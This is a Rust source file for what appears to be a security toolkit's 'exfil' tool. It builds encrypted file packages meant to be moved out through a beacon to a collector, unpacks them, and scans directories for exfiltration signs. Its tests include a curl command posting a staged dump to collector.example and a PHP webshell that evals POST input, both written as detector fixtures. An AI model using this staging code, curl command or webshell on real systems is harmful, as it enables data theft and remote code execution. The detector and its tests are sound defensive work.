    fn run_package(&self, input: &Value, ctx: &ToolCtx) -> anyhow::Result<ToolOutput> {
        let paths: Vec<String> = input
            .get("paths")
            .and_then(|v| v.as_array())
            .map(|a| {
                a.iter()
                    .filter_map(|v| v.as_str())
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                    .collect()
            })
            .ok_or_else(|| anyhow::anyhow!("missing required field `paths` (array of files)"))?;
        if paths.is_empty() {
            anyhow::bail!("`paths` must contain at least one file");
        }
        if paths.len() > MAX_ARTIFACTS {
            anyhow::bail!("at most {MAX_ARTIFACTS} files per package");
        }
        let mut files = Vec::with_capacity(paths.len());
        for p in &paths {
            files.push(confine_file(p, ctx)?);
        }
        files.sort();
        files.dedup();
        let encap_key = super::str_field(input, "encap_key")?;
        let encap_path = confine_file(&encap_key, ctx)?;
        let ek = load_encap_key(&encap_path)?;
        let package_id = new_package_id()?;
        let created = rfc3339_now();
        let source_host =
            super::opt_str_field(input, "source_host").unwrap_or_else(source_host_fallback);
        let (metadata_json, blobs) = build_envelope(&files, &package_id, &created, &source_host)?;
        let envelope = envelope_from_parts(&metadata_json, &blobs)?;
        let sealed = seal_package(&envelope, &ek)?;
        let out_path = match super::opt_str_field(input, "out") {
            Some(out) => confine_parent(&out, ctx)?,
            None => {
                let first_dir = files[0]
                    .parent()
                    .map(|p| p.to_path_buf())
                    .unwrap_or_else(|| ctx.config.paths.root.clone());
                let base = confine_existing_dir(&first_dir.to_string_lossy(), ctx)?;
                base.join(format!("lantern-{package_id}.lntnexf"))
            }
        };
        write_atomic(&out_path, &sealed, false)?;
        let meta: EnvelopeMetadata = serde_json::from_slice(&metadata_json)?;
        let artifacts: Vec<Value> = meta
            .artifacts
            .iter()
            .map(|a| json!({"name": a.name, "bytes": a.bytes, "sha256": a.sha256}))
            .collect();
        let data = json!({
            "action": "package",
            "package_id": package_id,
            "package": out_path.display().to_string(),
            "package_bytes": sealed.len(),
            "envelope_bytes": envelope.len(),
            "created": created,
            "source_host": source_host,
            "artifacts": artifacts,
            "transport": "pull this file through the beacon's existing push/pull transfer to the collector, then unpackage it there",
        });
        Ok(ToolOutput::ok(
            format!(
                "exfil package: {} artifact(s), {} encrypted bytes -> {}",
                artifacts.len(),
                sealed.len(),
                out_path.display()
            ),
            data,
        ))
    }

    fn run_unpackage(&self, input: &Value, ctx: &ToolCtx) -> anyhow::Result<ToolOutput> {
        let package = super::str_field(input, "package")?;
        let decap_key = super::str_field(input, "decap_key")?;
        let out_dir = super::str_field(input, "out_dir")?;
        let overwrite = input
            .get("overwrite")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        let pkg_path = confine_file(&package, ctx)?;
        let meta = std::fs::metadata(&pkg_path)?;
        if meta.len() > MAX_INPUT_PACKAGE_BYTES {
            anyhow::bail!(
                "package of {} bytes exceeds the {}-byte input cap",
                meta.len(),
                MAX_INPUT_PACKAGE_BYTES
            );
        }
        let bytes = std::fs::read(&pkg_path)?;
        let dk = load_decap_key(&confine_file(&decap_key, ctx)?)?;
        let env = open_package(&bytes, &dk)?;
        if env.len() > MAX_PACKAGE_BYTES + 1024 {
            anyhow::bail!("decrypted envelope exceeds the package size cap");
        }
        let (metadata, blobs) = parse_envelope(&env)?;
        let mut cursor = 0usize;
        let mut verified: Vec<(ArtifactMeta, &[u8])> = Vec::new();
        for a in &metadata.artifacts {
            let end = cursor + a.bytes;
            let blob = &blobs[cursor..end];
            if sha256_hex(blob) != a.sha256.to_ascii_lowercase() {
                anyhow::bail!(
                    "artifact `{}` failed its sha256 check after decryption",
                    a.name
                );
            }
            verified.push((a.clone(), blob));
            cursor = end;
        }
        let dir = confine_creatable_dir(&out_dir, ctx)?;
        let mut written: Vec<Value> = Vec::new();
        for (a, blob) in &verified {
            let target = dir.join(&a.name);
            write_atomic(&target, blob, overwrite)?;
            written.push(json!({
                "name": a.name,
                "bytes": a.bytes,
                "sha256": a.sha256,
                "written_to": target.display().to_string(),
            }));
        }
        let data = json!({
            "action": "unpackage",
            "package_id": metadata.package_id,
            "created": metadata.created,
            "source_host": metadata.source_host,
            "out_dir": dir.display().to_string(),
            "artifacts": written,
        });
        Ok(ToolOutput::ok(
            format!(
                "exfil unpackage: {} artifact(s) from package {} verified and extracted to {}",
                written.len(),
                metadata.package_id,
                dir.display()
            ),
            data,
        ))
    }

    fn run_inspect(&self, input: &Value, ctx: &ToolCtx) -> anyhow::Result<ToolOutput> {
        let package = super::str_field(input, "package")?;
        let pkg_path = confine_file(&package, ctx)?;
        let meta = std::fs::metadata(&pkg_path)?;
        if meta.len() > MAX_INPUT_PACKAGE_BYTES {
            anyhow::bail!(
                "package of {} bytes exceeds the {}-byte input cap",
                meta.len(),
                MAX_INPUT_PACKAGE_BYTES
            );
        }
        let bytes = std::fs::read(&pkg_path)?;
        let parsed = parse_package(&bytes)?;
        let data = json!({
            "action": "inspect",
            "package": pkg_path.display().to_string(),
            "format": FORMAT_ID,
            "total_bytes": parsed.total_bytes,
            "encapsulated_key_bytes": parsed.encap_ct.len(),
            "nonce_bytes": parsed.nonce.len(),
            "ciphertext_bytes": parsed.ciphertext.len(),
            "envelope_max_bytes": parsed.ciphertext.len().saturating_sub(TAG_LEN),
            "sha256_trailer": if parsed.trailer_ok { "ok" } else { "mismatch" },
            "sha256_trailer_hex": hex::encode(parsed.trailer_stored),
            "key_required": true,
        });
        let ok = parsed.trailer_ok;
        let summary = if ok {
            format!(
                "exfil inspect: {} package, {} bytes, integrity trailer ok (decryption needs the collector key)",
                FORMAT_ID,
                parsed.total_bytes
            )
        } else {
            format!(
                "exfil inspect: {} package, {} bytes, INTEGRITY TRAILER MISMATCH - corrupted or tampered",
                FORMAT_ID,
                parsed.total_bytes
            )
        };
        Ok(ToolOutput::new(summary, data, ok))
    }

    fn run_detect_action(&self, input: &Value, ctx: &ToolCtx) -> anyhow::Result<ToolOutput> {
        let path = super::str_field(input, "path")?;
        let root = confine_existing_dir(&path, ctx)?;
        let (findings, by_class, scanned, truncated) = run_detect(&root)?;
        let mut by_severity: BTreeMap<String, usize> = BTreeMap::new();
        for f in &findings {
            *by_severity.entry(f.severity.to_string()).or_insert(0) += 1;
        }
        let high = by_severity.get("high").copied().unwrap_or(0)
            + by_severity.get("critical").copied().unwrap_or(0);
        let findings_json: Vec<Value> = findings.iter().map(|f| f.to_json()).collect();
        let data = json!({
            "action": "detect",
            "path": root.display().to_string(),
            "findings": findings_json,
            "checked_summary": {
                "files_seen": scanned,
                "truncated": truncated,
                "findings_by_class": by_class,
                "findings_by_severity": by_severity,
                "pattern_classes": ["outbound-post", "staged-archive", "dropper-cve-2026-48908", "webshell", "encrypted-blob-writer"],
            },
        });
        Ok(ToolOutput::new(
            format!(
                "exfil detect: scanned {} file(s) under {} - {} finding(s) ({high} high)",
                scanned,
                root.display(),
                findings.len()
            ),
            data,
            high == 0,
        ))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::test_ctx;
    use serde_json::json;

    fn fixture_dir(ctx: &ToolCtx, name: &str) -> PathBuf {
        let dir = ctx.config.paths.root.join(format!("exfil_{name}"));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn write_file(path: &Path, content: &[u8]) {
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(path, content).unwrap();
    }

    async fn run(ctx: &ToolCtx, input: Value) -> anyhow::Result<ToolOutput> {
        Exfil.execute(input, ctx).await
    }

    async fn keygen_pair(ctx: &ToolCtx, tag: &str) -> (PathBuf, PathBuf) {
        let dir = fixture_dir(ctx, &format!("keys_{tag}"));
        let out = run(
            ctx,
            json!({"action": "keygen", "out_dir": dir.display().to_string()}),
        )
        .await
        .unwrap();
        (
            PathBuf::from(out.data["encap_key"].as_str().unwrap()),
            PathBuf::from(out.data["decap_key"].as_str().unwrap()),
        )
    }

    fn artifact_entries<'a>(out: &'a ToolOutput) -> &'a Vec<Value> {
        out.data["artifacts"].as_array().unwrap()
    }

    #[tokio::test]
    async fn round_trip_is_byte_identical_with_sha_verify() {
        let ctx = test_ctx();
        let (ek, dk) = keygen_pair(&ctx, "rt").await;
        let spool = fixture_dir(&ctx, "spool_rt");
        let evidence = spool.join("evidence");
        std::fs::create_dir_all(&evidence).unwrap();
        let a_bytes: Vec<u8> = (0..50_000u32).map(|i| (i % 251) as u8).collect();
        let b_bytes = b"report body with unicode \xf0\x9f\x94\x92 and\nlines\n".to_vec();
        write_file(&evidence.join("capture.bin"), &a_bytes);
        write_file(&evidence.join("report.txt"), &b_bytes);
        let out = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [evidence.join("capture.bin").display().to_string(), evidence.join("report.txt").display().to_string()],
                "encap_key": ek.display().to_string(),
                "source_host": "agent-7",
            }),
        )
        .await
        .unwrap();
        assert_eq!(artifact_entries(&out).len(), 2);
        let pkg = PathBuf::from(out.data["package"].as_str().unwrap());
        assert!(pkg.extension().unwrap() == "lntnexf");
        let inputs_before: BTreeMap<String, Vec<u8>> = ["capture.bin", "report.txt"]
            .iter()
            .map(|n| (n.to_string(), std::fs::read(evidence.join(n)).unwrap()))
            .collect();
        let extract = fixture_dir(&ctx, "extract_rt");
        let unpacked = run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": pkg.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap();
        for entry in artifact_entries(&unpacked) {
            let name = entry["name"].as_str().unwrap();
            let got = std::fs::read(extract.join(name)).unwrap();
            assert_eq!(
                &got, &inputs_before[name],
                "artifact {name} not byte-identical"
            );
            assert_eq!(sha256_hex(&got), entry["sha256"].as_str().unwrap());
        }
        assert_eq!(unpacked.data["package_id"], out.data["package_id"]);
        for (name, before) in &inputs_before {
            let after = std::fs::read(evidence.join(name)).unwrap();
            assert_eq!(&after, before, "input spool file {name} was modified");
        }
    }

    #[tokio::test]
    async fn tampered_ciphertext_fails_gcm() {
        let ctx = test_ctx();
        let (ek, dk) = keygen_pair(&ctx, "tamper").await;
        let spool = fixture_dir(&ctx, "spool_tamper");
        write_file(&spool.join("doc.txt"), b"secret report contents");
        let out = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [spool.join("doc.txt").display().to_string()],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap();
        let pkg = PathBuf::from(out.data["package"].as_str().unwrap());
        let mut bytes = std::fs::read(&pkg).unwrap();
        let flip_at = 7 + CT_LEN + NONCE_LEN + 3;
        bytes[flip_at] ^= 0x01;
        let tampered = spool.join("tampered.lntnexf");
        std::fs::write(&tampered, &bytes).unwrap();
        let extract = fixture_dir(&ctx, "extract_tamper");
        let err = run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": tampered.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("authentication failed") || msg.contains("trailer mismatch"),
            "{msg}"
        );
    }

    #[tokio::test]
    async fn wrong_key_fails_decapsulation() {
        let ctx = test_ctx();
        let (ek, _dk) = keygen_pair(&ctx, "wk_a").await;
        let (_ek2, dk2) = keygen_pair(&ctx, "wk_b").await;
        let spool = fixture_dir(&ctx, "spool_wk");
        write_file(&spool.join("d.txt"), b"payload");
        let out = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [spool.join("d.txt").display().to_string()],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap();
        let pkg = PathBuf::from(out.data["package"].as_str().unwrap());
        let extract = fixture_dir(&ctx, "extract_wk");
        let err = run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": pkg.display().to_string(),
                "decap_key": dk2.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("authentication failed"), "{err}");
    }

    #[tokio::test]
    async fn inspect_needs_no_key_and_reports_sizes() {
        let ctx = test_ctx();
        let (ek, dk) = keygen_pair(&ctx, "inspect").await;
        let spool = fixture_dir(&ctx, "spool_inspect");
        write_file(&spool.join("x.bin"), &[7u8; 12345]);
        let out = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [spool.join("x.bin").display().to_string()],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap();
        let pkg = PathBuf::from(out.data["package"].as_str().unwrap());
        let seen = run(
            &ctx,
            json!({"action": "inspect", "package": pkg.display().to_string()}),
        )
        .await
        .unwrap();
        assert_eq!(seen.data["format"], FORMAT_ID);
        assert_eq!(seen.data["encapsulated_key_bytes"], CT_LEN);
        assert_eq!(seen.data["sha256_trailer"], "ok");
        assert_eq!(seen.data["key_required"], true);
        let total = seen.data["total_bytes"].as_u64().unwrap();
        assert_eq!(total, std::fs::metadata(&pkg).unwrap().len());
        assert!(seen.data.get("artifacts").is_none());
        assert!(seen.data.get("package_id").is_none());
        let extract = fixture_dir(&ctx, "extract_inspect");
        run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": pkg.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap();
    }

    #[tokio::test]
    async fn trailer_tamper_is_caught_by_inspect_and_unpackage() {
        let ctx = test_ctx();
        let (ek, dk) = keygen_pair(&ctx, "trailer").await;
        let spool = fixture_dir(&ctx, "spool_trailer");
        write_file(&spool.join("t.txt"), b"trailer test");
        let out = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [spool.join("t.txt").display().to_string()],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap();
        let pkg = PathBuf::from(out.data["package"].as_str().unwrap());
        let mut bytes = std::fs::read(&pkg).unwrap();
        let last = bytes.len() - 1;
        bytes[last] ^= 0xff;
        let bad = spool.join("bad-trailer.lntnexf");
        std::fs::write(&bad, &bytes).unwrap();
        let seen = run(
            &ctx,
            json!({"action": "inspect", "package": bad.display().to_string()}),
        )
        .await
        .unwrap();
        assert_eq!(seen.data["sha256_trailer"], "mismatch");
        assert!(!seen.ok);
        let extract = fixture_dir(&ctx, "extract_trailer");
        let err = run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": bad.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("trailer mismatch"), "{err}");
    }

    #[tokio::test]
    async fn garbage_and_truncated_packages_are_rejected() {
        let ctx = test_ctx();
        let (_ek, dk) = keygen_pair(&ctx, "garbage").await;
        let dir = fixture_dir(&ctx, "garbage");
        let garbage = dir.join("garbage.lntnexf");
        let mut noise = vec![b'x'; 1300];
        noise[0] = b'N';
        std::fs::write(&garbage, &noise).unwrap();
        let err = run(
            &ctx,
            json!({"action": "inspect", "package": garbage.display().to_string()}),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("magic"), "{err}");
        let tiny = dir.join("tiny.lntnexf");
        std::fs::write(&tiny, b"nope").unwrap();
        let err_tiny = run(
            &ctx,
            json!({"action": "inspect", "package": tiny.display().to_string()}),
        )
        .await
        .unwrap_err();
        assert!(
            err_tiny.to_string().contains("below the minimum"),
            "{err_tiny}"
        );
        let truncated = dir.join("truncated.lntnexf");
        std::fs::write(&truncated, &MAGIC[..]).unwrap();
        let err2 = run(
            &ctx,
            json!({"action": "inspect", "package": truncated.display().to_string()}),
        )
        .await
        .unwrap_err();
        assert!(err2.to_string().contains("below the minimum"), "{err2}");
        let extract = fixture_dir(&ctx, "extract_garbage");
        let err3 = run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": garbage.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        assert!(err3.to_string().contains("magic"), "{err3}");
    }

    #[tokio::test]
    async fn total_size_cap_rejects_oversize_collection() {
        let ctx = test_ctx();
        let (ek, _dk) = keygen_pair(&ctx, "cap").await;
        let spool = fixture_dir(&ctx, "spool_cap");
        let big = spool.join("big.bin");
        let f = std::fs::File::create(&big).unwrap();
        f.set_len((MAX_PACKAGE_BYTES + 1) as u64).unwrap();
        let err = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [big.display().to_string()],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("cap"), "{err}");
        assert!(big.exists(), "oversize input must be left untouched");
    }

    #[tokio::test]
    async fn artifact_names_are_validated() {
        assert!(validate_artifact_name("ok-name.tar.zst").is_ok());
        assert!(validate_artifact_name("../escape").is_err());
        assert!(validate_artifact_name("a/b").is_err());
        assert!(validate_artifact_name("a\\b").is_err());
        assert!(validate_artifact_name("..").is_err());
        assert!(validate_artifact_name("").is_err());
        let long = "n".repeat(MAX_NAME_BYTES + 1);
        assert!(validate_artifact_name(&long).is_err());
    }

    #[tokio::test]
    async fn paths_outside_the_data_root_are_rejected() {
        let ctx = test_ctx();
        let outside = std::env::temp_dir().join("lantern-exfil-outside-probe.txt");
        std::fs::write(&outside, b"outside").unwrap();
        let err = run(
            &ctx,
            json!({"action": "package", "paths": [outside.display().to_string()], "encap_key": "k"}),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("data root"), "{err}");
        let err2 = run(
            &ctx,
            json!({"action": "detect", "path": std::env::temp_dir().display().to_string()}),
        )
        .await
        .unwrap_err();
        assert!(err2.to_string().contains("data root"), "{err2}");
        let _ = std::fs::remove_file(&outside);
    }

    #[tokio::test]
    async fn unpackage_is_append_only_without_overwrite() {
        let ctx = test_ctx();
        let (ek, dk) = keygen_pair(&ctx, "append").await;
        let spool = fixture_dir(&ctx, "spool_append");
        write_file(&spool.join("a.txt"), b"first");
        let out = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [spool.join("a.txt").display().to_string()],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap();
        let pkg = PathBuf::from(out.data["package"].as_str().unwrap());
        let extract = fixture_dir(&ctx, "extract_append");
        run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": pkg.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap();
        write_file(&extract.join("a.txt"), b"locally modified");
        let err = run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": pkg.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("refusing to overwrite"), "{err}");
        assert_eq!(
            std::fs::read(extract.join("a.txt")).unwrap(),
            b"locally modified"
        );
        run(
            &ctx,
            json!({
                "action": "unpackage",
                "package": pkg.display().to_string(),
                "decap_key": dk.display().to_string(),
                "out_dir": extract.display().to_string(),
                "overwrite": true,
            }),
        )
        .await
        .unwrap();
        assert_eq!(std::fs::read(extract.join("a.txt")).unwrap(), b"first");
    }

    #[tokio::test]
    async fn keygen_writes_exact_key_sizes() {
        let ctx = test_ctx();
        let (ek, dk) = keygen_pair(&ctx, "sizes").await;
        assert_eq!(std::fs::metadata(&ek).unwrap().len(), EK_LEN as u64);
        assert_eq!(std::fs::metadata(&dk).unwrap().len(), SEED_LEN as u64);
        let err = run(
            &ctx,
            json!({
                "action": "package",
                "paths": [],
                "encap_key": ek.display().to_string(),
            }),
        )
        .await
        .unwrap_err();
        assert!(err.to_string().contains("paths"), "{err}");
    }

    #[tokio::test]
    async fn detector_flags_curl_post_and_webshell_but_not_clean_file() {
        let ctx = test_ctx();
        let root = fixture_dir(&ctx, "detect");
        write_file(
            &root.join("beacon.sh"),
            b"#!/bin/sh\ncurl -s https://collector.example/ingest -d @/tmp/staging/dump.bin\n",
        );
        write_file(
            &root.join("wp-content").join("cache").join("shell.php"),
            b"<?php\n$k = $_POST['k'];\n$code = base64_decode($k);\neval($code);\n",
        );
        write_file(
            &root.join("README.md"),
            b"# Collector notes\n\nRun the nightly backup and review the report.\nContact ops@example.com.\n",
        );
        let out = run(
            &ctx,
            json!({"action": "detect", "path": root.display().to_string()}),
        )
        .await
        .unwrap();
        let findings = out.data["findings"].as_array().unwrap();
        let classes: Vec<&str> = findings
            .iter()
            .filter_map(|f| f["pattern_class"].as_str())
            .collect();
        assert!(classes.contains(&"outbound-post"), "{findings:?}");
        assert!(classes.contains(&"webshell"), "{findings:?}");
        let curl = findings
            .iter()
            .find(|f| f["pattern_class"] == "outbound-post")
            .unwrap();
        assert_eq!(curl["severity"], "high");
        assert!(curl["matched_snippet"].as_str().unwrap().contains("curl"));
        let shell = findings
            .iter()
            .find(|f| f["pattern_class"] == "webshell")
            .unwrap();
        assert_eq!(shell["severity"], "high");
        assert!(shell["file"].as_str().unwrap().ends_with("shell.php"));
        let clean = findings
            .iter()
            .find(|f| f["file"].as_str() == Some("README.md"));
        assert!(
            clean.is_none(),
            "clean file produced a false positive: {clean:?}"
        );
    }

    #[tokio::test]
    async fn detector_flags_dropper_dir_and_staged_archive() {
        let ctx = test_ctx();
        let root = fixture_dir(&ctx, "detect2");
        write_file(
            &root
                .join("site")
                .join("aspnet_client")
                .join("callback.aspx"),
            b"<%@ Page Language=\"C#\" %>",
        );
        write_file(
            &root.join("site").join("iconfont").join("icon.php"),
            b"<?php echo 'icons'; ?>",
        );
        write_file(
            &root.join("tmp2").join("backup-2026-12-31.zip"),
            b"PK\x03\x04placeholder",
        );
        write_file(
            &root.join("site").join("uploads").join("notes.txt"),
            b"innocent notes",
        );
        let out = run(
            &ctx,
            json!({"action": "detect", "path": root.display().to_string()}),
        )
        .await
        .unwrap();
        let findings = out.data["findings"].as_array().unwrap();
        let dropper = findings
            .iter()
            .find(|f| f["pattern_class"] == "dropper-cve-2026-48908")
            .expect("dropper finding for aspnet_client callback.aspx");
        assert_eq!(dropper["severity"], "high");
        assert!(dropper["file"].as_str().unwrap().contains("callback.aspx"));
        let staged = findings
            .iter()
            .find(|f| f["pattern_class"] == "staged-archive")
            .expect("staged archive finding");
        assert_eq!(staged["severity"], "medium");
        assert!(staged["file"]
            .as_str()
            .unwrap()
            .contains("backup-2026-12-31.zip"));
        assert!(
            !findings
                .iter()
                .any(|f| f["file"].as_str() == Some("site/uploads/notes.txt")),
            "innocent notes.txt must not be flagged: {findings:?}"
        );
    }

    #[tokio::test]
    async fn detector_flags_high_entropy_blob_and_lntnexf_writer() {
        let ctx = test_ctx();
        let root = fixture_dir(&ctx, "detect3");
        let blob: Vec<u8> = {
            let mut seed = 0x9e3779b9u64;
            (0..(1024 * 1024 + 4096))
                .map(|_| {
                    seed ^= seed << 13;
                    seed ^= seed >> 7;
                    seed ^= seed << 17;
                    (seed & 0xff) as u8
                })
                .collect()
        };
        write_file(&root.join("vault.dat"), &blob);
        write_file(
            &root.join("stage.sh"),
            b"#!/bin/sh\nhead -c 5 vault.dat | grep -q LNXE1 && echo encrypted-staging\n",
        );
        let out = run(
            &ctx,
            json!({"action": "detect", "path": root.display().to_string()}),
        )
        .await
        .unwrap();
        let findings = out.data["findings"].as_array().unwrap();
        let entropy = findings
            .iter()
            .find(|f| f["pattern_class"] == "encrypted-blob-writer" && f["file"] == "vault.dat")
            .expect("high-entropy finding");
        assert_eq!(entropy["severity"], "medium");
        assert!(entropy["matched_snippet"]
            .as_str()
            .unwrap()
            .contains("bits/byte"));
        assert!(
            findings
                .iter()
                .any(|f| f["pattern_class"] == "encrypted-blob-writer" && f["file"] == "stage.sh"),
            "magic-writing script finding: {findings:?}"
        );
    }

    #[test]
    fn rfc3339_shape_and_known_epoch() {
        let stamp = rfc3339_now();
        assert_eq!(stamp.len(), 20);
        assert!(stamp.ends_with('Z'));
        assert_eq!(stamp.as_bytes()[4], b'-');
        let (y, m, d) = civil_from_days(0);
        assert_eq!((y, m, d), (1970, 1, 1));
        let (y2, m2, d2) = civil_from_days(19_723);
        assert_eq!((y2, m2, d2), (2024, 1, 1));
    }

    #[test]
    fn entropy_helpers_and_format_constants() {
        assert!(shannon_entropy(&[0u8; 1000]) < 0.01);
        assert!(shannon_entropy(&[0u8, 1, 2, 3, 4, 5, 6, 7]) > 2.9);
        assert!(shannon_entropy(&[0u8, 255]) < 1.01);
        assert_eq!(EK_LEN, 1184);
        assert_eq!(CT_LEN, 1088);
        assert_eq!(MAGIC, b"LNXE1");
        assert_eq!(MAX_PACKAGE_BYTES, 8 * 1024 * 1024);
        assert_eq!(SEED_LEN, 64);
    }

    #[tokio::test]
    async fn unknown_action_rejected() {
        let ctx = test_ctx();
        let err = run(&ctx, json!({"action": "download"})).await.unwrap_err();
        assert!(err.to_string().contains("unknown action"), "{err}");
    }
}
